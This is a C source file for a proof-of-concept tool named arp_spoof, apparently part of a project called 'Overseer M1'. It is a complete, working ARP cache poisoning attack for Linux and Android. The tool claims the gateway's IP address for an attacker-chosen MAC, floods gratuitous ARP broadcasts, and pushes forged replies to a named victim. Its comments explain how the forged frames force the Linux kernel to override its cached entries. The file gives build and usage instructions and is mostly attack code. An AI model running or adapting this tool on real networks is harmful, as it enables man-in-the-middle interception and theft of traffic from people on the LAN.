/* arp_spoof — Overseer M1 PoC tool.
 *
 * Answers WhoHas(<gw_ip>) with <spoof_mac>, optionally floods broadcast
 * keepalives, and can push a target-unsolicited reply to a specific victim.
 * Self-contained C23, AF_PACKET, no dependencies.
 *
 * Build (host):      cc -std=c23 -Wall -Wextra -O2 tools/poc/arp_spoof.c -o arp_spoof
 * Build (android):   NDK clang --target=aarch64-linux-android21 --sysroot=$NDK/sysroot \
 *                     -D__ANDROID_API__=21 tools/poc/arp_spoof.c -o arp_spoof_arm64
 *
 * Usage:
 *   arp_spoof <iface> <gw_ip> [-m spoof_mac] [-u] [-k ms] [-t victim_ip]
 *     -m mac      MAC to claim for gw_ip (default: iface MAC)
 *     -u          unicast-only: answer requesters, no broadcast keepalive
 *     -k ms       keepalive interval in ms (default 1000)
 *     -t ip       victim IP to push-ARP to (MAC read from /proc/net/arp)
 *
 * Stop: SIGTERM/SIGINT.
 */
#define _DEFAULT_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <linux/if.h>         /* ifreq, IFNAMSIZ, RTA_* macros */
#include <linux/if_link.h>    /* IFLA_*, IFLA_RTA */
#include <linux/if_packet.h>  /* struct sockaddr_ll */
#include <linux/rtnetlink.h>  /* nlmsghdr, NLM_F_*, NLMSG_*, RTM_GETLINK */
#include <linux/sockios.h>    /* SIOCGIFHWADDR */
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define ETH_HDR_LEN 14
#define ARP_HDR_LEN 28
#define BUF_LEN (ETH_HDR_LEN + ARP_HDR_LEN + 16)
#ifndef ETH_P_ARP
#define ETH_P_ARP 0x0806
#endif
#ifndef NLA_HDRLEN
#define NLA_HDRLEN 8
#endif

/* libc (avoids net/if.h vs linux/if.h clash on the host). */
int if_nametoindex(const char *ifname);

/* Wire format is 1-byte packed: uint32_t after uint8_t[6] must not get
 * 2 pad bytes (verified: arm64 aarch64-linux-android clang aligns the
 * uint32_t to 4, silently corrupting the frame). */
#pragma pack(push, 1)
struct arp_msg {
  uint16_t hw;      /* 1 = Ethernet */
  uint16_t proto;   /* 0x0800 = IPv4 */
  uint8_t hwlen;    /* 6 */
  uint8_t protolen; /* 4 */
  uint16_t op;      /* 1 = request, 2 = reply */
  uint8_t sha[6];
  uint32_t spa;
  uint8_t tha[6];
  uint32_t tpa;
};
#pragma pack(pop)
_Static_assert(sizeof(struct arp_msg) == ARP_HDR_LEN, "arp_msg must be 28 bytes");

static volatile sig_atomic_t g_stop = 0;

static void on_sig(int s) { (void)s; g_stop = 1; }

static void parse_mac(const char *s, uint8_t out[6])
{
  unsigned int v[6];
  if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4],
             &v[5]) != 6) {
    fprintf(stderr, "arp_spoof: bad MAC '%s'\n", s);
    exit(1);
  }
  for (int i = 0; i < 6; i++)
    out[i] = (uint8_t)v[i];
}

static void print_mac(const uint8_t m[6])
{
  for (int i = 0; i < 6; i++)
    printf("%02x%s", m[i], i < 5 ? ":" : "");
}

static uint32_t parse_ip(const char *s)
{
  uint32_t v;
  if (inet_pton(AF_INET, s, &v) != 1) {
    fprintf(stderr, "arp_spoof: bad IP '%s'\n", s);
    exit(1);
  }
  return v;
}

static long now_ms(void)
{
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

/* Read MAC via RTNETLINK RTM_GETLINK dump (works where /sys is denied). */
static int read_mac_netlink(const char *ifname, uint8_t out[6])
{
  int fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);
  if (fd < 0)
    return 0;
  struct {
    struct nlmsghdr nh;
    struct ifinfomsg ifm;
  } req;
  memset(&req, 0, sizeof(req));
  req.nh.nlmsg_len = NLMSG_LENGTH(sizeof(struct ifinfomsg));
  req.nh.nlmsg_type = RTM_GETLINK;
  req.nh.nlmsg_flags = NLM_F_REQUEST | NLM_F_DUMP;
  req.ifm.ifi_family = AF_UNSPEC;
  if (send(fd, &req, req.nh.nlmsg_len, 0) < 0) {
    close(fd);
    return 0;
  }

  int found = 0;
  char buf[65536];
  for (;;) {
    ssize_t n = recv(fd, buf, sizeof(buf), 0);
    if (n <= 0)
      break;
    struct nlmsghdr *h = (struct nlmsghdr *)buf;
    for (; NLMSG_OK(h, (size_t)n); h = NLMSG_NEXT(h, n)) {
      if (h->nlmsg_type == NLMSG_DONE)
        goto done;
      if (h->nlmsg_type == NLMSG_ERROR)
        goto done;
      if (h->nlmsg_type != RTM_NEWLINK)
        continue;
      struct ifinfomsg *ifm = (struct ifinfomsg *)NLMSG_DATA(h);
      struct rtattr *rta = IFLA_RTA(ifm);
      int len = NLMSG_PAYLOAD(h, sizeof(*ifm));
      uint8_t mac[6] = {0};
      int have_mac = 0, have_name = 0;
      char name[IFNAMSIZ] = {0};
      for (; RTA_OK(rta, (unsigned)len); rta = RTA_NEXT(rta, len)) {
        if (rta->rta_type == IFLA_ADDRESS &&
            rta->rta_len >= RTA_LENGTH(6)) {
          memcpy(mac, RTA_DATA(rta), 6);
          have_mac = 1;
        } else if (rta->rta_type == IFLA_IFNAME &&
                   rta->rta_len > NLA_HDRLEN) {
          int l = rta->rta_len - NLA_HDRLEN;
          if (l >= (int)sizeof(name))
            l = sizeof(name) - 1;
          memcpy(name, RTA_DATA(rta), l);
          have_name = 1;
        }
      }
      if (have_name && have_mac && strcmp(name, ifname) == 0) {
        memcpy(out, mac, 6);
        found = 1;
        break;
      }
    }
  }
done:
  close(fd);
  return found;
}

/* Read the interface MAC: sysfs -> RTNETLINK -> SIOCGIFHWADDR. */
static int read_mac_sysfs(const char *ifname, uint8_t out[6])
{
  char path[128];
  snprintf(path, sizeof(path), "/sys/class/net/%s/address", ifname);
  FILE *f = fopen(path, "r");
  if (f) {
    char line[32] = {0};
    int ok = fgets(line, sizeof(line), f) != NULL;
    fclose(f);
    if (ok) {
      parse_mac(line, out);
      return 1;
    }
    fprintf(stderr, "arp_spoof: short read on %s\n", path);
  } else {
    fprintf(stderr, "arp_spoof: fopen(%s): %s\n", path, strerror(errno));
  }
  if (read_mac_netlink(ifname, out))
    return 1;
  int cfd = socket(AF_INET, SOCK_DGRAM, 0);
  if (cfd < 0)
    return 0;
  struct ifreq ifr;
  memset(&ifr, 0, sizeof(ifr));
  strncpy(ifr.ifr_name, ifname, IFNAMSIZ - 1);
  if (ioctl(cfd, SIOCGIFHWADDR, &ifr) < 0) {
    fprintf(stderr, "arp_spoof: SIOCGIFHWADDR: %s\n", strerror(errno));
    close(cfd);
    return 0;
  }
  memcpy(out, ifr.ifr_hwaddr.sa_data, 6);
  close(cfd);
  return 1;
}

/* Read MAC for an IP from /proc/net/arp (kernel ARP cache). 0 on miss. */
static int read_neigh(uint32_t ip, uint8_t out[6])
{
  char ipstr[32];
  inet_ntop(AF_INET, &ip, ipstr, sizeof(ipstr));
  FILE *f = fopen("/proc/net/arp", "r");
  if (!f)
    return 0;
  int found = 0;
  char line[256];
  fgets(line, sizeof(line), f); /* header */
  while (fgets(line, sizeof(line), f)) {
    char laddr[32] = {0};
    char mac[32] = {0};
    unsigned int flags = 0;
    /* /proc/net/arp: IP, HW type, Flags, HW address, Mask, Device.
     * REACHABLE prints 0x2; a PERMANENT entry prints 0x6 (VALID|REACHABLE
     * view) — accept both, the MAC is what matters. */
    if (sscanf(line, "%31s %*x %x %31s", laddr, &flags, mac) == 3 &&
        (flags & 2) /* ATF_COM bit: REACHABLE(0x2) and PERMANENT(0x6) both set it */ && strcmp(laddr, ipstr) == 0) {
      parse_mac(mac, out);
      found = 1;
      break;
    }
  }
  fclose(f);
  return found;
}

int main(int argc, char **argv)
{
  if (argc < 3) {
    fprintf(stderr,
            "usage: %s <iface> <gw_ip> [-m spoof_mac] [-u] [-k ms] "
            "[-t victim_ip]\n",
            argv[0]);
    return 1;
  }
  const char *ifname = argv[1];
  uint32_t gw_ip = parse_ip(argv[2]);
  uint8_t spoof_mac[6] = {0};
  int mac_set = 0;
  int unicast_only = 0;
  long keepalive_ms = 1000;
  uint32_t victim_ip = 0;

  for (int i = 3; i < argc; i++) {
    if (!strcmp(argv[i], "-m") && i + 1 < argc) {
      parse_mac(argv[++i], spoof_mac);
      mac_set = 1;
    } else if (!strcmp(argv[i], "-u")) {
      unicast_only = 1;
    } else if (!strcmp(argv[i], "-k") && i + 1 < argc) {
      keepalive_ms = atol(argv[++i]);
    } else if (!strcmp(argv[i], "-t") && i + 1 < argc) {
      victim_ip = parse_ip(argv[++i]);
    } else {
      fprintf(stderr, "arp_spoof: unknown arg '%s'\n", argv[i]);
      return 1;
    }
  }
  if (keepalive_ms < 100)
    keepalive_ms = 100;

  int ifidx = if_nametoindex(ifname);
  if (ifidx <= 0) {
    fprintf(stderr, "arp_spoof: no interface '%s'\n", ifname);
    return 1;
  }

  if (!mac_set) { /* default: claim our own MAC */
    if (!read_mac_sysfs(ifname, spoof_mac)) {
      fprintf(stderr, "arp_spoof: cannot read MAC of '%s'\n", ifname);
      return 1;
    }
  }

  int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
  if (fd < 0) {
    perror("arp_spoof: socket");
    return 1;
  }
  struct sockaddr_ll ll;
  memset(&ll, 0, sizeof(ll));
  ll.sll_family = AF_PACKET;
  ll.sll_ifindex = (unsigned)ifidx;
  ll.sll_protocol = htons(ETH_P_ARP);
  if (bind(fd, (void *)&ll, sizeof(ll)) < 0) {
    perror("arp_spoof: bind");
    return 1;
  }
  struct timeval tv = { .tv_sec = 0, .tv_usec = 20000 };
  setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

  signal(SIGINT, on_sig);
  signal(SIGTERM, on_sig);

  printf("arp_spoof: iface=%s gw=", ifname);
  {
    char gws[32];
    inet_ntop(AF_INET, &gw_ip, gws, sizeof(gws));
    printf("%s spoof_mac=", gws);
  }
  print_mac(spoof_mac);
  printf(" mode=%s keepalive=%ldms victim=%s\n", unicast_only ? "unicast" : "broadcast",
         keepalive_ms, victim_ip ? "set" : "none");

  char buf[BUF_LEN];
  long last_ka = now_ms();
  long last_stats = now_ms();
  unsigned long req_seen = 0, replies = 0, keepalives = 0, pushes = 0;

  for (;;) {
    if (g_stop)
      break;
    ssize_t n = recv(fd, buf, sizeof(buf), 0);
    if (n > 0) {
      uint8_t *eth = (uint8_t *)buf;
      uint16_t ether_type = ((uint16_t)eth[12] << 8) | eth[13];
      if (n >= (ssize_t)(ETH_HDR_LEN + ARP_HDR_LEN) && ether_type == ETH_P_ARP) {
        const struct arp_msg *a = (const struct arp_msg *)(eth + ETH_HDR_LEN);
        if (ntohs(a->op) == 1 && a->tpa == gw_ip) {
          req_seen++;
          /* Reply to the requester (both modes). */
          uint8_t out[BUF_LEN];
          uint8_t *o = out;
          if (unicast_only)
            memcpy(o, a->sha, 6);
          else
            memset(o, 0xff, 6);
          memcpy(o + 6, spoof_mac, 6);
          o[12] = 0x08;
          o[13] = 0x06;
          struct arp_msg *r = (struct arp_msg *)(o + ETH_HDR_LEN);
          memset(r, 0, sizeof(*r));
          r->hw = htons(1);
          r->proto = htons(0x0800);
          r->hwlen = 6;
          r->protolen = 4;
          r->op = htons(2);
          memcpy(r->sha, spoof_mac, 6);
          r->spa = gw_ip;
          if (unicast_only) {
            memcpy(r->tha, a->sha, 6);
            r->tpa = a->spa;
          }
          sendto(fd, out, ETH_HDR_LEN + ARP_HDR_LEN, 0, (void *)&ll, sizeof(ll));
          replies++;
        }
      }
    }

    long t = now_ms();
    if (t - last_ka >= keepalive_ms) {
      last_ka = t;
      if (!unicast_only) {
        /* Proper GARP: broadcast reply with tpa == spa and tha == sha.
         * Kernel arp_process: is_garp => override => accepted even while
         * the cached entry is REACHABLE (see net/ipv4/arp.c, arp_is_garp). */
        uint8_t out[BUF_LEN];
        uint8_t *o = out;
        memset(o, 0xff, 6);
        memcpy(o + 6, spoof_mac, 6);
        o[12] = 0x08;
        o[13] = 0x06;
        struct arp_msg *r = (struct arp_msg *)(o + ETH_HDR_LEN);
        memset(r, 0, sizeof(*r));
        r->hw = htons(1);
        r->proto = htons(0x0800);
        r->hwlen = 6;
        r->protolen = 4;
        r->op = htons(2);
        memcpy(r->sha, spoof_mac, 6);
        r->spa = gw_ip;
        memcpy(r->tha, spoof_mac, 6);
        r->tpa = gw_ip;
        sendto(fd, out, ETH_HDR_LEN + ARP_HDR_LEN, 0, (void *)&ll, sizeof(ll));
        keepalives++;
      }
      if (victim_ip) {
        uint8_t vmac[6];
        if (read_neigh(victim_ip, vmac)) {
          uint8_t out[BUF_LEN];
          uint8_t *o = out;
          memcpy(o, vmac, 6);
          memcpy(o + 6, spoof_mac, 6);
          o[12] = 0x08;
          o[13] = 0x06;
          struct arp_msg *r = (struct arp_msg *)(o + ETH_HDR_LEN);
          memset(r, 0, sizeof(*r));
          r->hw = htons(1);
          r->proto = htons(0x0800);
          r->hwlen = 6;
          r->protolen = 4;
          r->op = htons(2);
          memcpy(r->sha, spoof_mac, 6);
          r->spa = gw_ip;
          /* target-unsolicited GARP: tpa = spa, tha = sha => kernel
             treats it as GARP (unconditional override), even unicast */
          memcpy(r->tha, spoof_mac, 6);
          r->tpa = gw_ip;
          sendto(fd, out, ETH_HDR_LEN + ARP_HDR_LEN, 0, (void *)&ll, sizeof(ll));
          pushes++;
        }
      }
    }

    if (t - last_stats >= 5000) {
      last_stats = t;
      printf("arp_spoof: who-has=%lu replies=%lu keepalives=%lu pushes=%lu\n",
             req_seen, replies, keepalives, pushes);
      fflush(stdout);
    }
  }

  close(fd);
  printf("arp_spoof: stopped (who-has=%lu replies=%lu keepalives=%lu pushes=%lu)\n",
         req_seen, replies, keepalives, pushes);
  return 0;
}
